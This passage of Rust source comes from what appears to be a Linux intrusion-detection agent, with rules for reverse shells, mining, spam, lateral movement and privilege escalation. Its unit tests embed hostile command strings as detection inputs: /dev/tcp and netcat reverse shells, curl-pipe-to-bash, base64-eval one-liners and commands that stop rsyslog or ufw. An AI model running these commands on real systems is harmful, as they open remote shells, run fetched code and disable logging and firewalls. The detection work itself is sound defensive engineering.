            "bash -c eval \"$(echo eA== | base64 -d)\"", "sh -c $(echo eA== | base64 -d)", "bash -c bash <(echo eA== | base64 -d)"] {
            assert!(super::base64_executed(c), "{c}");
        }
    }

    #[test]
    fn impairment_key_per_service() {
        assert_eq!(crate::behavior::impairment_target("sh -c systemctl stop rsyslog ; systemctl disable rsyslog").as_deref(), Some("rsyslog"));
        assert_eq!(crate::behavior::impairment_target("systemctl stop ufw").as_deref(), Some("ufw"));
        assert_eq!(crate::behavior::impairment_target("systemctl stop firewalld.service").as_deref(), Some("firewalld"));
        assert_ne!(crate::behavior::impairment_target("systemctl stop rsyslog"), crate::behavior::impairment_target("systemctl stop ufw"));
    }

    #[test]
    fn mkfifo_only_as_command() {
        let r = super::suspicious_cmd();
        // as a command: directly, with a path, in a command chain (reverse shell pattern)
        assert!(r.is_match("mkfifo /tmp/f"));
        assert!(r.is_match("/usr/bin/mkfifo /tmp/f"));
        assert!(r.is_match("sh -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 1.2.3.4 4444 >/tmp/f"));
        assert!(r.is_match("bash -c 'mkfifo p && cat p'"));
        // only as a path in the argument (initramfs build under dpkg)
        assert!(!r.is_match("basename /usr/lib/klibc/bin/mkfifo"));
        assert!(!r.is_match("cp -a /usr/lib/klibc/bin/mkfifo /var/tmp/mkinitramfs_AbC123/bin"));
        assert!(!r.is_match("dpkg -L klibc-utils | grep mkfifo"));
    }

    #[test]
    fn odd_paths() {
        assert!(super::odd_exe("/tmp/.x/kworker", None).is_some());
        assert!(super::odd_exe("/usr/bin/bash (deleted)", None).is_none()); // replaced by an update
        assert!(super::odd_exe("/tmp/does-not-exist-xyz (deleted)", None).is_some());
        assert!(super::odd_exe("/tmp/.mount_CollabXy/usr/bin/coolwsd", None).is_some()); // not mounted → just a name
        assert!(super::odd_exe("/home/a/.cache/x", None).is_none());
        assert!(super::odd_exe("/usr/sbin/nginx", None).is_none());
        assert!(super::odd_exe("/var/www/.hidden/x", None).is_some());
        // deleted + file with the same name put back: treated as "replaced by an update" only in system directories
        let f = std::env::temp_dir().join(format!("odd-{}", std::process::id()));
        std::fs::write(&f, "x").unwrap();
        assert!(super::odd_exe(&format!("{} (deleted)", f.display()), None).is_some());
        std::fs::remove_file(&f).ok();
        assert!(super::odd_exe("/var/www/html/../../usr/bin/bash (deleted)", None).is_some());
    }
}

/// Periodic check: reverse shells (including ones created before the start) and outgoing connections.
pub fn sweep(seen: &mut HashSet<String>) -> Vec<Detection> {
    let mut out = Vec::new();
    let conns = net::established();
    if conns.is_empty() {
        return out;
    }
    let owners = net::socket_owners();
    let listening = net::listening_ports();
    let mut by_pid: HashMap<u32, Vec<&net::Conn>> = HashMap::new();
    for c in &conns {
        if let Some(pid) = owners.get(&c.inode) {
            by_pid.entry(*pid).or_default().push(c);
        }
    }
    for (pid, cs) in by_pid {
        let Some(p) = proc::info(pid) else { continue };
        if let Some(d) = tunnel_or_disguise(pid, &p, &proc::chain(pid, 6)) {
            push(&mut out, seen, d);
        }
        let exe = base(&p.exe).to_string();
        for c in &cs {
            if c.remote_is_local() {
                continue;
            }
            let remote = c.remote();
            // Outgoing SMTP from a program that is not a mail server → suspected spam. Only port 25
            // (direct delivery to foreign mail servers, typical of spam scripts). 465/587 = sending via a
            // mailbox with login – WordPress SMTP plugins, Nextcloud, Laravel and scripts do that every day.
            if c.rport == 25 && !net::is_inbound(c, &listening) && !mail_server(&p.exe, &p.cmdline, &trust::system_program_file) {
                push(&mut out, seen, det("smtp_non_mta", "high", format!("Suspected spam: {} connects to mail server {remote}", p.comm),
                    format!("{}\nSMTP connection (port {}) from a program that is not a mail server", p.cmdline, c.rport), &p, proc::chain(pid, 6), format!("{}|{}", p.comm, c.rport)));
            }
            // L7: lateral movement – SSH/database connection to another host outside an admin's SSH session
            if lateral::watched(c.rport) && !net::is_inbound(c, &listening) && trust::benign(pid as i32).is_none() && !trust::own_descendant(pid as i32, 16) {
                let chain = proc::chain(pid, 6);
                if !lateral::admin_session(&chain) && lateral::note_global(&format!("{}|{remote}", p.exe)) {
                    let web = chain.iter().any(|x| is_web(x));
                    push(&mut out, seen, det("lateral_connection", if web { "critical" } else { "high" },
                        format!("Connection to another server ({}): {} → {remote}", lateral::service(c.rport), p.comm),
                        format!("{}\nProgram: {}\nNew {} connection to {remote} without an admin SSH session in the process chain – after a break-in, attackers move on to other servers this way. Wanted targets (backups, remote database) are learned in the first 7 days.",
                            p.cmdline, p.exe, lateral::service(c.rport)), &p, chain, format!("{}|{remote}", p.exe)));
                }
            }
            // Mining: pool port or mining program. The pool port only counts for outgoing connections –
            // for incoming ones (e.g. SSH) the remote port is the client's random source port.
            let miner_cmd = p.cmdline.to_lowercase();
            if (MINING_PORTS.contains(&c.rport) && !net::is_inbound(c, &listening) && trust::benign(pid as i32).is_none()) || miner_cmd.contains("xmrig") || miner_cmd.contains("stratum") {
                let sev = if miner_cmd.contains("xmrig") || miner_cmd.contains("stratum") { "critical" } else { "high" };
                push(&mut out, seen, det("crypto_mining", sev, format!("Suspected mining: {} connects to {remote}", p.comm),
                    format!("{}\nDestination port {} is typical of mining pools", p.cmdline, c.rport), &p, proc::chain(pid, 6), format!("{}|{remote}", p.comm)));
            }
        }
        // program from /tmp or deleted opens outgoing connections (malware, remote control)
        if let Some(why) = odd_exe(&p.exe, Some(pid as i32)).filter(|_| !docker_cli_plugin(&p.exe, proc::info(p.ppid).map(|i| i.exe).as_deref())) {
            if let Some(c) = cs.iter().find(|c| !c.remote_is_local()) {
                push(&mut out, seen, det("odd_exe_network", "critical", format!("{why} and connects to the outside: {}", p.comm),
                    format!("{}\nProgram: {}\nConnection to {}", p.cmdline, p.exe, c.remote()), &p, proc::chain(pid, 6), format!("{}|{}", p.exe, c.remote())));
            }
        }
        // reverse shell created before the agent started
        if SHELLS.contains(&exe.as_str()) || SHELLS.contains(&p.comm.as_str()) {
            if let Some(remote) = net::stdio_remote(pid) {
                push(&mut out, seen, det("reverse_shell", "critical", format!("Reverse shell: {} with network connection to {remote}", p.comm),
                    format!("{}\nInput/output is a TCP connection to {remote}", p.cmdline), &p, proc::chain(pid, 6), format!("{}|{remote}", p.comm)));
            }
        }
    }
    out
}

fn push(out: &mut Vec<Detection>, seen: &mut HashSet<String>, d: Detection) {
    // report only once per key in the agent (the server deduplicates as well)
    if seen.insert(format!("{}|{}", d.rule, d.key)) {
        out.push(d);
    }
}

/// Key of the single web-account reports (web_user_recon/-tamper): account, what was done and the program (0.9.13) –
/// a second program doing the same within the 10-minute dedupe window is reported as well (purple run 07.12.2026:
/// `grep … /etc/passwd` 129 s after `cat /etc/passwd` was swallowed); the same program again stays one report
fn web_user_key(acc: &str, what: &str, comm: &str) -> String {
    format!("{acc}|{what}|{comm}")
}

/// The same detection (rule + key) at most every 10 min; bounded so that endless new keys cannot grow it forever
#[derive(Default)]
struct Dedupe {
    recent: HashMap<String, Instant>,
}

impl Dedupe {
    const WINDOW: Duration = Duration::from_secs(600);

    fn admit(&mut self, d: &Detection, now: Instant) -> bool {
        let k = format!("{}|{}", d.rule, d.key);
        if self.recent.len() > 5_000 {
            self.recent.retain(|_, t| now.duration_since(*t) < Self::WINDOW);
            if self.recent.len() > 5_000 {
                self.recent.clear();
            }
        }
        if self.recent.get(&k).map(|t| now.duration_since(*t) > Self::WINDOW).unwrap_or(true) {
            self.recent.insert(k, now);
            return true;
        }
        false
    }
}

/// Process starts not evaluated because the detection thread was behind (queue full; kept in the process memory module
/// since 0.9.12 so the heartbeat can send it)
pub use tyrosd_core::proctable::EXEC_QUEUE_FULL;

/// Start detection: process starts (if the proc connector is available) + periodic check.
pub fn run(stop: &'static AtomicBool, emit: impl Fn(Detection) + Send + Sync + 'static) {
    let emit = std::sync::Arc::new(emit);
    {
        let emit = emit.clone();
        // 0.9.7: receiving and evaluating are separate threads. The receiver only records the process (command line
        // first, in the process memory) and hands it on; the detections run in their own thread. Before, one thread did
        // both and under load later process starts waited in the kernel queue until their command line was gone.
        enum Work {
            Exec(u32),
            Uid(u32, (Option<u32>, Option<u32>), u32),
        }
        let (tx, rx) = std::sync::mpsc::sync_channel::<Work>(8192);
        std::thread::Builder::new()
            .name("detect-exec".into())
            .spawn(move || {
                // the same detection at most every 10 min (shared by process starts and user changes)
                let mut recent = Dedupe::default();
                let mut once = |d: Detection| {
                    if recent.admit(&d, Instant::now()) {
                        emit(d);
                    }
                };
                while let Ok(w) = rx.recv() {
                    match w {
                        Work::Exec(pid) => {
                            if let Some(d) = on_exec(pid) {
                                once(d);
                            }
                        }
                        // E1: process becomes root through setuid & co. (kernel report)
                        Work::Uid(pid, prev, euid) => {
                            if let Some(d) = escalation(pid, prev, euid) {
                                once(d);
                            }
                        }
                    }
                }
            })
            .ok();
        std::thread::Builder::new()
            .name("detect-exec-recv".into())
            .spawn(move || {
                // 0.9.12: a receive error no longer ends process-start detection for good – the supervisor starts the
                // listener again (1 s … 60 s pause) and counts it; a listener without progress is reported as stalled
                let beat = tyrosd_core::supervise::register("proc_connector", true);
                let exec = |pid| {
                    if tx.try_send(Work::Exec(pid)).is_err() {
                        EXEC_QUEUE_FULL.fetch_add(1, Ordering::Relaxed);
                    }
                };
                // 0.9.16: in its own PID namespace (container without --pid=host) the kernel ignores the proc
                // connector subscription and its PIDs do not fit our /proc – program starts via fanotify there
                let own_ns = execns::own_pid_namespace();
                if own_ns {
                    tyrosd_core::elog!("[tyrosecd] own PID namespace (container): process starts via fanotify instead of the proc connector");
                }
                let r = tyrosd_core::supervise::supervise(&beat, stop, |beat| {
                    if own_ns {
                        return execns::listen(stop, beat, exec);
                    }
                    procconn::listen(stop, beat, exec, |pid, prev, euid| {
                        if let Some(p) = prev {
                            if tx.try_send(Work::Uid(pid, p, euid)).is_err() {
                                EXEC_QUEUE_FULL.fetch_add(1, Ordering::Relaxed);
                            }
                        }
                    })
                });
                if let Some(e) = r {
                    tyrosd_core::elog!("[tyrosecd] process starts not available ({e}) – periodic check only");
                }
            })
            .ok();
    }
    std::thread::Builder::new()
        .name("detect-sweep".into())
        .spawn(move || {
            let mut seen = HashSet::new();
            let mut last_reset = Instant::now();
            // Package B: log tampering, hidden processes, kernel modules – every 30 s
            let mut watch = system::Watch::default();
            let mut round = 0u32;
            while !stop.load(Ordering::Relaxed) {
                for d in sweep(&mut seen) {
                    emit(d);
                }
                // kernel modules every 5 s (0.9.7), the full system round every 30 s
                // findings about a lasting state (hidden process, mount over /proc) are reported once per 6 h; findings
                // about an event (log deleted, audit switched off, module loaded) every time it happens (0.9.8: the
                // deletion of a log that had been emptied 40 minutes earlier was swallowed) – bursts are bundled centrally
                let mut report = |(rule, sev, title, detail, key): system::Finding| {
                    if !system::lasting_state(rule) || seen.insert(format!("{rule}|{key}")) {
                        emit(Detection { rule: rule.into(), severity: sev.into(), title, detail, pid: 0, exe: String::new(), proc_chain: vec![], key, chain: String::new() });
                    }
                };
                if round % 6 != 0 {
                    for f in watch.fast_round() {
                        report(f);
                    }
                }
                if round % 6 == 0 {
                    let cand = if tyrosd_core::proctable::active() { tyrosd_core::proctable::running(Duration::from_secs(10)) } else { vec![] };
                    for f in watch.round(&cand) {
                        report(f);
                    }
                }
                round = round.wrapping_add(1);
                // every 10 min: how many process starts were seen, how many without a readable command line, how many
                // could not be evaluated (0.9.7 – measured coverage of the process-start detection)
                if round % 120 == 0 {
                    use tyrosd_core::proctable::{EXEC_NO_CMDLINE, EXEC_TOTAL};
                    let (t, n, q) = (EXEC_TOTAL.load(Ordering::Relaxed), EXEC_NO_CMDLINE.load(Ordering::Relaxed), EXEC_QUEUE_FULL.load(Ordering::Relaxed));
                    if t > 0 {
                        tyrosd_core::elog!("[tyrosecd] process starts: {t} seen, {n} without command line ({:.2} %), {q} not evaluated (queue full)", 100.0 * n as f64 / t as f64);
                    }
                }
                if last_reset.elapsed() > Duration::from_secs(6 * 3600) {
                    seen.clear(); // report persisting findings again every 6 h
                    last_reset = Instant::now();
                }
                for _ in 0..5 {
                    // every 5 s (plan "security": outgoing connections in near real time)
                    if stop.load(Ordering::Relaxed) {
                        return;
                    }
                    std::thread::sleep(Duration::from_secs(1));
                }
            }
        })
        .ok();
}

#[cfg(test)]
mod dbus_tests {
    #[test]
    fn dbus_activation_only_for_system_programs() {
        let c = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert!(super::dbus_activation(&c(&["sh", "dbus-daemon"]), "/bin/sh"), "root-owned system program started by dbus-daemon");
        assert!(!super::dbus_activation(&c(&["sh", "bash"]), "/bin/sh"), "other parent");
        assert!(!super::dbus_activation(&c(&["x", "dbus-daemon"]), "/tmp/x"), "not a system program");
    }

    #[test]
    fn sudo_pipeline_only_ended_shells() {
        let i = |exe: &str, cmd: &str, gone: bool| super::proc::Info { pid: 1, ppid: 1, comm: "bash".into(), exe: exe.into(), cmdline: cmd.into(), gone };
        assert!(super::sudo_pipeline(&i("/usr/bin/bash", "bash -c echo x | sudo -S sh -c true", true)));
        assert!(!super::sudo_pipeline(&i("/usr/bin/bash", "bash -c echo x | sudo -S sh -c true", false)), "still running");
        assert!(!super::sudo_pipeline(&i("/tmp/x", "x | sudo -S sh", true)), "not a shell");
        assert!(!super::sudo_pipeline(&i("/usr/bin/bash", "bash -i", true)));
        // D-Bus user: only with a root-owned system program
        assert!(!super::from_messagebus(0, "/tmp/x"));
    }

    #[test]
    fn fusermount_counts_as_suid_helper() {
        let yes = |_: &str| true;
        let no = |_: &str| false;
        // live 07.12.2026: fusermount3 ← xdg-document-po ← systemd
        assert!(super::fuse_helper("fusermount3", "/usr/bin/fusermount3", yes));
        assert!(super::fuse_helper("fusermount3", "", yes), "gone, no recorded program");
        assert!(super::fuse_helper("fusermount", "/bin/fusermount (deleted)", yes), "replaced by an update");
        assert!(super::fuse_helper("fusermount3", "/usr/libexec/xdg-document-portal", yes), "portal image recorded before the exec");
        // still an escalation: the name alone, a program elsewhere, no SUID helper installed, other names
        assert!(!super::fuse_helper("fusermount3", "/tmp/fusermount3", yes));
        assert!(!super::fuse_helper("fusermount3", "/home/a/.local/bin/fusermount3", yes));
        assert!(!super::fuse_helper("fusermount3", "/usr/bin/../../tmp/x", yes));
        assert!(!super::fuse_helper("fusermount3", "/usr/bin/bash", yes));
        assert!(!super::fuse_helper("fusermount3", "/usr/bin/fusermount3", no));
        assert!(!super::fuse_helper("bash", "/usr/bin/fusermount3", yes));
        assert!(!super::fuse_helper("exploit", "", yes));
    }

    #[test]
    fn fuse_portal_only_narrow() {
        let c = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        let chain = c(&["xdg-document-po", "xdg-document-po", "systemd"]);
        // /bin/sh stands in for a root-owned system program in the test environment
        assert!(!super::fuse_portal(&chain, "/bin/sh", true), "other program name");
        assert!(!super::fuse_portal(&chain, "/tmp/xdg-document-portal", true), "not a system folder");
        assert!(!super::fuse_portal(&c(&["xdg-document-po", "bash"]), "/usr/libexec/xdg-document-portal", true), "other parent");
        assert!(!super::fuse_portal(&chain, "/usr/libexec/xdg-document-portal", false), "still running → normal check");
    }

    /// 0.9.14: uid → root of an ended child of xdg-document-portal with neither name nor program recorded
    #[test]
    fn unnamed_portal_child_only_narrow() {
        use super::proc::Info;
        let i = |comm: &str, exe: &str, gone: bool| Info { pid: 4242, ppid: 4200, comm: comm.into(), exe: exe.into(), cmdline: String::new(), gone };
        let portal = |comm: &str, exe: &str| Some(Info { pid: 4200, ppid: 1500, comm: comm.into(), exe: exe.into(), cmdline: String::new(), gone: false });
        let gp = |comm: &str| Some(Info { pid: 1500, ppid: 1, comm: comm.into(), exe: String::new(), cmdline: String::new(), gone: false });
        let (yes, no) = (|_: &str| true, |_: &str| false);
        let ok = portal("xdg-document-po", "/usr/libexec/xdg-document-portal");
        let sd = gp("systemd");
        let env: &[u8] = b"HOME=/home/u\0XDG_RUNTIME_DIR=/run/user/1000\0PATH=/usr/bin\0";
        let e = Some(env);
        let f = |c: &Info, pp: Option<&Info>, g: Option<&Info>, en: Option<&[u8]>| super::unnamed_portal_child(c, pp, g, en, yes, yes);
        // the real desktop case: fusermount3 child of xdg-document-portal (started by systemd --user), ended, nothing recorded
        assert!(f(&i("", "", true), ok.as_ref(), sd.as_ref(), e));
        assert!(f(&i(" ", "", true), ok.as_ref(), gp("dbus-daemon").as_ref(), e));
        assert!(f(&i("", "", true), portal("xdg-document-po", "/usr/lib/xdg-desktop-portal/xdg-document-portal").as_ref(), gp("dbus-broker-lau").as_ref(), e));
        // everything else stays an escalation
        assert!(!f(&i("9", "", true), ok.as_ref(), sd.as_ref(), e), "a name of digits is a name");
        assert!(!f(&i("", "", false), ok.as_ref(), sd.as_ref(), e), "still running");
        assert!(!f(&i("bash", "", true), ok.as_ref(), sd.as_ref(), e), "has a name");
        assert!(!f(&i("", "/tmp/x", true), ok.as_ref(), sd.as_ref(), e), "has a program");
        assert!(!f(&i("", "", true), None, sd.as_ref(), e), "parent unknown");
        assert!(!f(&i("", "", true), portal("bash", "/usr/bin/bash").as_ref(), sd.as_ref(), e), "other parent");
        assert!(!f(&i("", "", true), portal("xdg-document-po", "/tmp/xdg-document-portal").as_ref(), sd.as_ref(), e), "parent not in a system folder");
        assert!(!f(&i("", "", true), portal("xdg-document-po", "/usr/bin/../../tmp/xdg-document-portal").as_ref(), sd.as_ref(), e));
        assert!(!f(&i("", "", true), portal("xdg-document-po", "/usr/libexec/other").as_ref(), sd.as_ref(), e), "other program");
        assert!(!super::unnamed_portal_child(&i("", "", true), ok.as_ref(), sd.as_ref(), e, yes, no), "portal program writable by others");
        assert!(!super::unnamed_portal_child(&i("", "", true), ok.as_ref(), sd.as_ref(), e, no, yes), "no SUID FUSE helper installed");
        // review 0.9.14: portal started by the user with a preloaded library, or not by systemd/D-Bus
        for bad in [&b"HOME=/h\0LD_PRELOAD=/tmp/x.so\0"[..], b"LD_LIBRARY_PATH=/tmp\0", b"A=1\0LD_AUDIT=/tmp/a.so\0"] {
            assert!(!f(&i("", "", true), ok.as_ref(), sd.as_ref(), Some(bad)), "{}", String::from_utf8_lossy(bad));
        }
        assert!(!f(&i("", "", true), ok.as_ref(), sd.as_ref(), None), "environment unreadable");
        for g in ["bash", "sh", "gdb", "python3", "xdg-document-po"] {
            assert!(!f(&i("", "", true), ok.as_ref(), gp(g).as_ref(), e), "grandparent {g}");
        }
        assert!(!f(&i("", "", true), ok.as_ref(), None, e), "grandparent unknown");
    }
}

#[cfg(test)]
mod tests {
    fn link(comm: &str, exe: &str) -> proc::Link {
        proc::Link { comm: comm.into(), exe: exe.into(), cmdline: String::new() }
    }

    #[test]
    fn go_build_artifacts_need_a_go_parent_from_a_system_path() {
        let exe = "/tmp/go-build3047386514/b001/exe/generate_cert";
        let ok = |_: &str| true;
        let no = |_: &str| false;
        let chain = |go: proc::Link| vec![link("generate_cert", exe), go, link("bash", "/usr/bin/bash")];
        // evidence case (tenant 14, 26.12.2026): go run in a container /tmp
        assert!(super::go_build_artifact(exe, &chain(link("go", "/usr/local/go/bin/go")), &ok));
        assert!(super::go_build_artifact("/tmp/go-build1/b001/pkg.test", &chain(link("go", "/usr/bin/go")), &ok));
        // the exemption is only for the odd_exe rule: the path is still odd
        assert!(super::odd_exe(exe, None).is_some());
        // counter-checks: same name from another parent, renamed go, go from /tmp, file not a system program, deeper/other paths
        assert!(!super::go_build_artifact(exe, &chain(link("bash", "/usr/bin/bash")), &ok), "not started by go");
        assert!(!super::go_build_artifact(exe, &chain(link("go", "/tmp/go")), &ok), "go from /tmp");
        assert!(!super::go_build_artifact(exe, &chain(link("go", "/tmp/x/go")), &ok));
        assert!(!super::go_build_artifact(exe, &chain(link("go", "/usr/bin/bash")), &ok), "comm forged, program is bash");
        assert!(!super::go_build_artifact(exe, &chain(link("go", "/usr/local/go/bin/go")), &no), "host file check fails, no container");
        assert!(!super::go_build_artifact(exe, &[link("generate_cert", exe)], &ok), "no parent");
        assert!(!super::go_build_artifact(exe, &chain(link("go", "/home/u/go")), &ok), "go outside the program folders");
        for bad in ["/tmp/go-build1/b001/exe/../../x", "/tmp/go-build1/b002/exe/x", "/tmp/go-buildx/b001/exe/x", "/tmp/go-build1/b001/exe/a/b", "/tmp/go-build1/b001/x",
            "/var/tmp/go-build1/b001/exe/x", "/tmp/evil/go-build1/b001/exe/x", "/tmp/go-build1/b001/exe/x y"] {
            assert!(!super::go_build_artifact(bad, &[link("x", bad), link("go", "/usr/bin/go")], &ok), "{bad}");
        }
        // container: the host cannot see the file, a Go install path with a container runtime above counts
        let c = vec![link("generate_cert", exe), link("go", "/usr/local/go/bin/go"), link("bash", "/bin/bash"), link("containerd-shim", "/usr/bin/containerd-shim-runc-v2")];
        assert!(super::go_build_artifact(exe, &c, &no));
        let c2 = vec![link("generate_cert", exe), link("go", "/usr/local/go/bin/go"), link("bash", "/bin/bash")];
        assert!(!super::go_build_artifact(exe, &c2, &no), "no container runtime above");
        let c3 = vec![link("generate_cert", exe), link("go", "/opt/evil/go"), link("containerd-shim", "/x")];
        assert!(!super::go_build_artifact(exe, &c3, &no), "unknown go path");
    }

    use super::*;

    #[test]
    fn suspicious_patterns() {
        for c in ["bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "nc -e /bin/sh 1.2.3.4 4444", "curl http://x/y.sh | bash", "python3 -c import socket,os;s=socket.socket()", "chmod +x /tmp/.x", "./xmrig -o stratum+tcp://pool"] {
            assert!(suspicious_cmd().is_match(c), "{c}");
        }
        for c in ["sh -c /usr/sbin/sendmail -t -i", "convert in.jpg out.png", "git pull", "bash /usr/local/bin/backup.sh"] {
            assert!(!suspicious_cmd().is_match(c), "{c}");
        }
    }

    #[test]
    fn dracut_fifo_only_plain_in_its_folder() {
        let ch = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        let d = ch(&["mkfifo", "dracut", "50-dracut.insta", "kernel-install", "sh", "dnf"]);
        assert!(dracut_fifo("mkfifo /var/tmp/dracut.F5eIDS/systemd-cat", &d));
        assert!(dracut_fifo("/usr/bin/mkfifo /tmp/dracut.cLPXgx/systemd-cat", &d));
        assert!(!dracut_fifo("mkfifo /var/tmp/dracut.F5eIDS/systemd-cat", &ch(&["mkfifo", "bash", "sshd"])));
        assert!(!dracut_fifo("mkfifo /tmp/f", &d));
        assert!(!dracut_fifo("sh -c mkfifo /tmp/dracut.abcdef/p; cat /tmp/dracut.abcdef/p | sh -i", &d));
    }

    #[test]
    fn appimage_unmount_only_plain() {
        assert!(appimage_unmount("fusermount -u -q -z -- /tmp/.mount_CollabjIprLa"));
        assert!(appimage_unmount("/usr/bin/fusermount3 -uz /tmp/.mount_Obsidi8Xk2"));
        assert!(!appimage_unmount("fusermount -u /tmp/.mount_x; curl http://a/b | sh"));
        assert!(!appimage_unmount("fusermount -u /tmp/.x/payload"));
        assert!(!appimage_unmount("/tmp/.mount_abc/run"));
    }

    #[test]
    fn web_parents() {
        assert!(is_web("php-fpm8.3"));
        assert!(is_web("php8.2"));
        assert!(is_web("apache2"));
        assert!(!is_web("sshd"));
    }

    /// 0.9.13 (purple run 07.12.2026, art-T1087.001-3): a second program with the same discovery verb is reported, the
    /// same program again stays one report per 10 minutes
    #[test]
    fn dedupe_includes_the_program_for_web_user_reports() {
        let mut d = Dedupe::default();
        let t = Instant::now();
        let det = |rule: &str, key: String| Detection { rule: rule.into(), key, ..Default::default() };
        assert!(d.admit(&det("web_user_recon", web_user_key("www-data", "read:/etc/passwd", "cat")), t));
        assert!(d.admit(&det("web_user_recon", web_user_key("www-data", "read:/etc/passwd", "grep")), t + Duration::from_secs(129)), "other program");
        assert!(!d.admit(&det("web_user_recon", web_user_key("www-data", "read:/etc/passwd", "cat")), t + Duration::from_secs(200)), "same program");
        assert!(!d.admit(&det("web_user_recon", web_user_key("www-data", "read:/etc/passwd", "grep")), t + Duration::from_secs(300)));
        assert!(d.admit(&det("web_user_recon", web_user_key("www-data", "read:/etc/passwd", "cat")), t + Duration::from_secs(601)), "after 10 min");
        assert!(d.admit(&det("web_user_tamper", web_user_key("www-data", "files securely deleted (shred/srm/wipe)", "shred")), t));
        assert!(d.admit(&det("web_user_tamper", web_user_key("www-data", "files securely deleted (shred/srm/wipe)", "srm")), t));
        // other rules keep their keys: same key → one report
        assert!(d.admit(&det("security_discovery", "ps aux | grep wazuh".into()), t));
        assert!(!d.admit(&det("security_discovery", "ps aux | grep wazuh".into()), t + Duration::from_secs(10)));
        assert_ne!(web_user_key("www-data", "id", "id"), web_user_key("www-data", "id", "busybox"));
    }

    #[test]
    fn web_accounts_from_passwd() {
        let pw = "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n\
                  nginx:x:996:994::/var/lib/nginx:/sbin/nologin\nalice:x:1000:1000::/home/alice:/bin/bash\nhttp:x:0:0::/:/bin/sh\nbroken\n";
        assert_eq!(web_accounts_from(pw), vec![(33, "www-data".to_string()), (996, "nginx".to_string())]);
    }

    /// 0.9.15 (RB-1): exceptions by parent name only for parents whose program is a system program of that name
    #[test]
    fn exceptions_need_the_program_path() {
        let sys = |p: &str| trust::program_dir(p);
        let l = |comm: &str, exe: &str, cmd: &str| proc::Link { comm: comm.into(), exe: exe.into(), cmdline: cmd.into() };
        let names = |v: &[proc::Link]| proc::trusted_names(v, &sys);
        // legitimate monitoring, login banner and cron chains keep their exception
        for chain in [
            vec![l("uname", "/usr/bin/uname", "uname -a"), l("nrpe", "/usr/sbin/nrpe", "/usr/sbin/nrpe -c /etc/nagios/nrpe.cfg -d")],
            vec![l("ps", "/usr/bin/ps", "ps aux"), l("check_procs", "/usr/lib/nagios/plugins/check_procs", "/usr/lib/nagios/plugins/check_procs -w 250")],
            vec![l("ps", "/usr/bin/ps", "ps"), l("check_mem", "/usr/bin/perl", "/usr/bin/perl /usr/local/nagios/libexec/check_mem -w 90"), l("nrpe", "/usr/sbin/nrpe", "nrpe")],
            vec![l("uname", "/usr/bin/uname", "uname"), l("50-landscape-sy", "/usr/bin/dash", "/bin/sh /etc/update-motd.d/50-landscape-sysinfo")],
            vec![l("ip", "/usr/sbin/ip", "ip a"), l("sh", "/usr/bin/dash", "/bin/sh -e /etc/cron.daily/x"), l("run-parts", "/usr/bin/run-parts", "run-parts /etc/cron.daily")],
            vec![l("w", "/usr/bin/w", "w"), l("run-parts", "/usr/bin/bash", "/bin/bash /usr/bin/run-parts /etc/cron.hourly")],
            vec![l("id", "/usr/bin/id", "id"), l("tyrosecd", "/opt/tyrosecd/bin/tyrosecd", "/usr/local/bin/tyrosecd run")],
        ] {
            assert!(behavior::routine_recon(&names(&chain)), "{chain:?}");
        }
        // stays an alarm: renamed programs, a system interpreter under a monitoring name, an inline command
        for chain in [
            vec![l("uname", "/usr/bin/uname", "uname -a"), l("nrpe", "/tmp/nrpe", "/tmp/nrpe")],
            vec![l("uname", "/usr/bin/uname", "uname -a"), l("check_x", "/dev/shm/.k/check_x", "./check_x")],
            vec![l("id", "/usr/bin/id", "id"), l("check_x", "/usr/bin/bash", "/tmp/check_x")],
            vec![l("id", "/usr/bin/id", "id"), l("puppet", "/usr/bin/python3.12", "/home/a/puppet /home/a/x.py")],
            vec![l("id", "/usr/bin/id", "id"), l("csf", "/usr/bin/env", "/tmp/csf bash")],
            vec![l("id", "/usr/bin/id", "id"), l("run-parts", "/usr/bin/bash", "bash -c id")],
            vec![l("id", "/usr/bin/id", "id"), l("bash", "/usr/bin/bash", "-bash"), l("sshd", "/usr/sbin/sshd", "sshd: root@pts/0")],
        ] {
            assert!(!behavior::routine_recon(&names(&chain)), "{chain:?}");
        }
        // firewall managers and cron likewise
        assert!(behavior::firewall_manager(&names(&[l("iptables", "/usr/sbin/iptables", "iptables -F"), l("fail2ban-server", "/usr/bin/python3.12", "/usr/bin/python3 /usr/bin/fail2ban-server -xf start")])));
        assert!(!behavior::firewall_manager(&names(&[l("iptables", "/usr/sbin/iptables", "iptables -F"), l("ufw", "/var/tmp/ufw", "ufw")])));
    }

    #[test]
    fn mail_server_by_program_file() {
        let sys = |p: &str| trust::program_dir(p);
        for (exe, cmd) in [("/usr/lib/postfix/sbin/smtp", "smtp -t unix -u -c"), ("/usr/sbin/exim4", "/usr/sbin/exim4 -bd -q30m"), ("/usr/bin/msmtp", "msmtp -t"),
            ("/usr/libexec/postfix/master", "/usr/libexec/postfix/master -w")] {
            assert!(mail_server(exe, cmd, &sys), "{exe}");
        }
        // spam script named like a mail server, copied mail server, interpreter
        for (exe, cmd) in [("/tmp/exim4", "exim4"), ("/var/www/html/wp-content/uploads/postfix", "postfix"), ("/usr/bin/python3.12", "python3 /tmp/sendmail"),
            ("/usr/bin/perl", "perl -e x"), ("", "")] {
            assert!(!mail_server(exe, cmd, &sys), "{exe}");
        }
    }

    /// V4-01 (0.9.15): the application writing its own cache stays quiet, a foreign program in web context is reported
    #[test]
    fn foreign_writers_in_cache_folders() {
        let ch = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        // the application itself: php-fpm, mod_php, php CLI as web account, LiteSpeed
        assert_eq!(foreign_cache_writer("/usr/sbin/php-fpm8.3", &ch(&["php-fpm8.3", "php-fpm8.3"]), true), None);
        assert_eq!(foreign_cache_writer("/usr/sbin/apache2", &ch(&["apache2", "apache2"]), true), None);
        assert_eq!(foreign_cache_writer("/usr/bin/php8.3", &ch(&["php", "cron"]), true), None);
        assert_eq!(foreign_cache_writer("/opt/plesk/php/8.2/bin/php-cgi", &ch(&["php-cgi", "httpd"]), false), None);
        assert_eq!(foreign_cache_writer("/usr/local/lsws/fcgi-bin/lsphp", &ch(&["lsphp", "litespeed"]), true), None);
